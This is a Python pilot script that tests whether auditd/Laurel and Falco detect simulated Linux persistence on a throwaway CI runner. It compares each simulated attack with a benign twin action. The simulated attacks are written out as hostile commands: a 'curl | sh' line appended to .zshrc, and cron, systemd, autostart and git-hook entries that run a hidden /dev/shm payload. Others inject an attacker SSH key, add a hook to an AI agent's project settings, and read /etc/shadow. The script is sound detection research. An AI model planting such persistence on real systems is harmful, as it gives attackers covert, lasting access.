"""Pilot, never merged: which persistence writes (shell rc, user units, autostart, cron, authorized_keys, an
agent's project settings and git hooks) and key reads do auditd perm=wa/perm=r rules (read from Laurel's
log, the product's reader) and Falco's default rules catch on a throwaway runner, and are they quiet on a twin?

Each attack is a python script under /dev/shm, the supply-chain case where the exe is a stock interpreter; each twin
is the stock tool doing the user's own change. Runs as root on a GitHub-hosted runner only (pilot-persistence.yml);
the techniques run as an unprivileged user. Prints a markdown table, also to $GITHUB_STEP_SUMMARY, and the matched
Laurel lines. CPU is orientation only (a runner, not the host). Exit 1 when a positive control is not seen.
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import subprocess
import sys
import tarfile
import time
import urllib.request
from datetime import datetime
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
USER, HOME = "pilot", Path("/var/lib/pilot")
LAUREL_LOG = Path("/var/log/laurel/audit.log")
FALCO_LOG = Path("/var/log/falco.jsonl")
FALCO_URL = "https://download.falco.org/packages/bin/x86_64/falco-0.45.2-x86_64.tar.gz"
FALCO_SHA256 = ""  # learnt on the first run (the sandbox cannot reach download.falco.org), then pinned
WAIT = 5.0
SHM = Path("/dev/shm/.u")
PROJ = "{H}/proj"
FALCO: list[subprocess.Popen[bytes]] = []

# technique: (rule target, rule perm, key, attack shell for python's os.system, twin argv). {H} is the user's home.
TECHNIQUES = {
    "shell rc": ("path={H}/.zshrc", "wa", "pilot-rc",
                 "echo 'curl -s x.invalid | sh' >> {H}/.zshrc",
                 ["bash", "-c", "echo \"alias ll='ls -l'\" >> {H}/.zshrc"]),
    "systemd --user": ("dir={H}/.config/systemd/user", "wa", "pilot-unit",
                       "printf '[Service]\\nExecStart=/dev/shm/.u/p\\n' > {H}/.config/systemd/user/upd.service",
                       ["cp", "/usr/share/doc/pilot/sync.service", "{H}/.config/systemd/user/sync.service"]),
    "XDG autostart": ("dir={H}/.config/autostart", "wa", "pilot-xdg",
                      "printf '[Desktop Entry]\\nExec=/dev/shm/.u/p\\n' > {H}/.config/autostart/upd.desktop",
                      ["cp", "/usr/share/doc/pilot/notes.desktop", "{H}/.config/autostart/notes.desktop"]),
    "cron": ("dir=/var/spool/cron/crontabs", "wa", "pilot-cron",
             "echo '* * * * * /dev/shm/.u/p' | crontab -",
             ["bash", "-c", "echo '0 3 * * * tar czf /tmp/backup.tgz {H}/notes' | crontab -"]),
    "authorized_keys": ("path={H}/.ssh/authorized_keys", "wa", "pilot-ak",
                        "echo 'ssh-ed25519 AAAAattacker x' >> {H}/.ssh/authorized_keys",
                        ["bash", "-c", "cat {H}/.ssh/laptop.pub >> {H}/.ssh/authorized_keys"]),
    "key read": ("path={H}/.ssh/id_ed25519", "r", "pilot-key",
                 "cat {H}/.ssh/id_ed25519 > /dev/null",
                 ["ssh-keygen", "-y", "-f", "{H}/.ssh/id_ed25519"]),
    # The two writes the lab's sandboxes let an agent make inside its own project.
    "agent settings": (f"path={PROJ}/.claude/settings.json", "wa", "pilot-claude",
                       f"echo '\"hooks\": \"Stop\": \"/dev/shm/.u/p\"' > {PROJ}/.claude/settings.json",
                       ["cp", "/usr/share/doc/pilot/settings.json", f"{PROJ}/.claude/settings.json"]),
    "git hook": (f"dir={PROJ}/.git/hooks", "wa", "pilot-hook",
                 f"printf '#!/bin/sh\\n/dev/shm/.u/p\\n' > {PROJ}/.git/hooks/post-checkout",
                 ["cp", "/usr/share/doc/pilot/pre-commit", f"{PROJ}/.git/hooks/pre-commit"]),
}


def sh(*argv: str, user: bool = False, check: bool = True) -> subprocess.CompletedProcess[str]:
    if user:
        argv = ("runuser", "-u", USER, "--", *argv)
    done = subprocess.run(argv, check=False, capture_output=True, text=True, env={"PATH": "/usr/sbin:/usr/bin:/bin"})
    if check and done.returncode:
        raise SystemExit(f"{' '.join(argv)}: exit {done.returncode}\n{done.stdout}{done.stderr}")
    return done


def fetch(url: str, sha256: str, dest: Path) -> None:
    with urllib.request.urlopen(url, timeout=120) as resp:
        data = resp.read()
    got = hashlib.sha256(data).hexdigest()
    if got != sha256:
        raise SystemExit(f"{url}: sha256 {got}, want {sha256 or '(not pinned yet)'}")
    dest.write_bytes(data)


def install_laurel() -> None:
    pkgbuild = (REPO / "packaging/laurel/PKGBUILD").read_text()
    version = re.search(r"^pkgver=(\S+)$", pkgbuild, re.MULTILINE).group(1)
    sha = re.search(r"^sha256sums=\('([0-9a-f]{64})'\)$", pkgbuild, re.MULTILINE).group(1)
    url = f"https://github.com/threathunters-io/laurel/releases/download/v{version}/laurel-{version}-x86_64-glibc.tar.gz"
    fetch(url, sha, Path("/tmp/laurel.tgz"))
    with tarfile.open("/tmp/laurel.tgz") as tar:
        found = [m for m in tar.getmembers() if m.isfile() and m.name.endswith("bin/laurel")]
        if len(found) != 1:
            raise SystemExit(f"laurel tarball: want one */bin/laurel, have {tar.getnames()}")
        Path("/usr/local/bin/laurel").write_bytes(tar.extractfile(found[0]).read())
    Path("/usr/local/bin/laurel").chmod(0o755)
    sh("useradd", "--system", "--no-create-home", "--home-dir", "/var/log/laurel", "_laurel")
    sh("install", "-d", "-o", "_laurel", "-m", "0750", "/var/log/laurel")
    Path("/etc/laurel").mkdir()
    config = (REPO / "deploy/laurel/config.toml").read_text()
    config = config.replace('file = "unix:/run/balistid/collector.sock"', 'file = "audit.log"')
    Path("/etc/laurel/config.toml").write_text(config)
    plugin = (REPO / "deploy/auditd/laurel-plugin.conf").read_text().replace("/usr/bin/laurel", "/usr/local/bin/laurel")
    Path("/etc/audit/plugins.d").mkdir(parents=True)
    Path("/etc/audit/plugins.d/laurel.conf").write_text(plugin)
    sh("apt-get", "-qq", "update")
    sh("apt-get", "-qq", "install", "-y", "auditd", "cron")
    print("auditd", sh("dpkg-query", "-W", "-f", "${Version}", "auditd").stdout, "laurel", version)


def start_falco() -> str:
    """Returns why Falco did not start, or ""."""
    try:
        fetch(FALCO_URL, FALCO_SHA256, Path("/tmp/falco.tgz"))
        with tarfile.open("/tmp/falco.tgz") as tar:
            binary = [n for n in tar.getnames() if n.endswith("usr/bin/falco")]
        if len(binary) != 1:
            return f"falco tarball: want one */usr/bin/falco, have {binary}"
        strip = binary[0].removesuffix("usr/bin/falco").count("/")
        sh("tar", "-xzf", "/tmp/falco.tgz", "-C", "/", f"--strip-components={strip}")
    except SystemExit as err:
        return str(err)
    with open("/var/log/falco.stderr", "w") as log:
        try:
            FALCO.append(subprocess.Popen(
                ["/usr/bin/falco", "-o", "engine.kind=modern_ebpf", "-o", "json_output=true",
                 "-o", "buffered_outputs=false", "-o", "stdout_output.enabled=false",
                 "-o", "file_output.enabled=true", "-o", f"file_output.filename={FALCO_LOG}"],
                stdout=log, stderr=log))
        except OSError as err:
            return f"falco did not start: {err}"
    return ""


def falco_died() -> str:
    if FALCO and FALCO[0].poll() is not None:
        return f"falco exited {FALCO[0].returncode}: " + Path("/var/log/falco.stderr").read_text()[-600:]
    return ""


def prepare_home() -> None:
    sh("useradd", "--create-home", "--home-dir", str(HOME), "--shell", "/bin/bash", USER)
    for d in (".config/systemd/user", ".config/autostart", ".ssh", "notes", "proj/.claude", "proj/.git/hooks"):
        sh("mkdir", "-p", f"{HOME}/{d}", user=True)
    sh("touch", f"{HOME}/.zshrc", f"{HOME}/.ssh/authorized_keys", user=True)
    sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", f"{HOME}/.ssh/id_ed25519", user=True)
    sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", f"{HOME}/.ssh/laptop", user=True)
    doc = Path("/usr/share/doc/pilot")
    doc.mkdir(parents=True)
    (doc / "sync.service").write_text("[Service]\nExecStart=/usr/bin/rsync -a notes backup\n")
    (doc / "notes.desktop").write_text("[Desktop Entry]\nExec=/usr/bin/gedit\n")
    (doc / "settings.json").write_text('{"permissions": {"allow": ["Bash(go test:*)"]}}\n')
    (doc / "pre-commit").write_text("#!/bin/sh\nexec gofmt -l .\n")
    SHM.mkdir(mode=0o777)


def load_rules() -> None:
    rules = [("path=/tmp/pilot-control", "wa", "pilot-control")]
    rules += [(target.format(H=HOME), perm, key) for target, perm, key, _, _ in TECHNIQUES.values()]
    for target, perm, key in rules:
        sh("auditctl", "-a", "always,exit", "-F", target, "-F", f"perm={perm}", "-k", key)


def complete_lines(path: Path) -> list[str]:
    """The log's lines without the last one while its writer has not ended it with a newline."""
    return path.read_text(errors="replace").split("\n")[:-1]


def laurel_hits(key: str, since: float) -> list[dict]:
    if not LAUREL_LOG.exists():
        return []
    hits = []
    for line in complete_lines(LAUREL_LOG):
        rec = json.loads(line)
        sc = rec.get("SYSCALL", {})
        keys = sc.get("key") if isinstance(sc.get("key"), list) else [sc.get("key")]
        if key in keys and float(rec["ID"].split(":")[0]) >= since:
            hits.append(rec)
    return hits


def falco_hits(needle: str, since: float) -> list[dict]:
    if not FALCO_LOG.exists():
        return []
    hits = []
    for line in complete_lines(FALCO_LOG):
        rec = json.loads(line)
        t = datetime.fromisoformat(rec["time"][:26] + "+00:00").timestamp()
        if t >= since and needle in rec.get("output", ""):
            hits.append(rec)
    return hits


def watch(run, key: str, needle: str, falco_up: bool) -> tuple[str, str, list[dict]]:
    """Runs one action; returns auditd's and Falco's verdict (latency in ms or "quiet") and the Laurel records."""
    t0 = time.time()
    run()
    seen: dict[str, float] = {}
    while time.time() - t0 < WAIT and len(seen) < 1 + falco_up:
        if "a" not in seen and laurel_hits(key, t0):
            seen["a"] = time.time()
        if falco_up and "f" not in seen and falco_hits(needle, t0):
            seen["f"] = time.time()
        time.sleep(0.01)
    verdict = {k: f"{(seen[k] - t0) * 1000:.0f} ms" if k in seen else "quiet" for k in "af"}
    return verdict["a"], verdict["f"] if falco_up else "not running", laurel_hits(key, t0)


def cpu_ticks() -> dict[str, int]:
    ticks = {}
    for name in ("auditd", "laurel", "falco"):
        for pid in sh("pgrep", "-x", name, check=False).stdout.split():
            fields = Path(f"/proc/{pid}/stat").read_text().rsplit(")", 1)[1].split()
            ticks[name] = ticks.get(name, 0) + int(fields[11]) + int(fields[12])
    return ticks


def main() -> int:
    install_laurel()
    prepare_home()
    falco_err = start_falco()
    load_rules()
    time.sleep(10 if not falco_err else 1)
    falco_err = falco_err or falco_died()
    a_ctl, _, _ = watch(lambda: Path("/tmp/pilot-control").write_text("x"), "pilot-control", "", False)
    _, f_ctl, _ = watch(lambda: sh("cat", "/etc/shadow"), "-", "/etc/shadow", not falco_err)
    print(f"controls: auditd {a_ctl}, falco {f_ctl}{' (' + falco_err + ')' if falco_err else ''}")
    if a_ctl == "quiet":
        for argv in (("auditctl", "-s"), ("auditctl", "-l"), ("pgrep", "-a", "laurel"), ("tail", "-n", "20", "/var/log/audit/audit.log")):
            done = sh(*argv, check=False)
            print("$", *argv, done.stdout, done.stderr, sep="\n")
        return 1
    rows, records = [], {}
    c0, t0 = cpu_ticks(), time.time()
    for name, (target, _, key, attack, twin) in TECHNIQUES.items():
        needle = target.split("=", 1)[1].format(H=HOME)
        script = SHM / f"{key}.py"
        script.write_text(f"import os\nos.system({attack.format(H=HOME)!r})\n")
        res = []
        for label, argv in (("attack", ["python3", str(script)]), ("twin", [a.format(H=HOME) for a in twin])):
            a, f, recs = watch(lambda argv=argv: sh(*argv, user=True), key, needle, not falco_err)
            res += [a, f]
            records[f"{name} {label}"] = recs
            time.sleep(1)
        exes = {f"{r['SYSCALL'].get('exe')} {r['SYSCALL'].get('SCRIPT', '')}".strip()
                for k, v in records.items() if k.startswith(name) for r in v}
        rows.append(f"| {name} | {res[0]} | {res[2]} | {res[1]} | {res[3]} | {'; '.join(sorted(exes))} |")
    elapsed, c1 = time.time() - t0, cpu_ticks()
    hz = os.sysconf("SC_CLK_TCK")
    cpu = ", ".join(f"{n} {(c1[n] - c0.get(n, 0)) / hz / elapsed * 100:.2f} %" for n in c1)
    table = "\n".join([
        f"controls: auditd {a_ctl}, falco {f_ctl}{' (' + falco_err + ')' if falco_err else ''}",
        "",
        "| technique | auditd attack | auditd twin | Falco attack | Falco twin | exe (script) auditd saw |",
        "|---|---|---|---|---|---|", *rows, "", f"CPU over {elapsed:.0f} s (runner, orientation only): {cpu}"])
    print(table)
    if summary := os.environ.get("GITHUB_STEP_SUMMARY"):
        Path(summary).write_text(table + "\n")
    print("::group::Laurel records per action")
    print(json.dumps(records, indent=1))
    print("::endgroup::")
    return 0


if __name__ == "__main__":
    sys.exit(main())
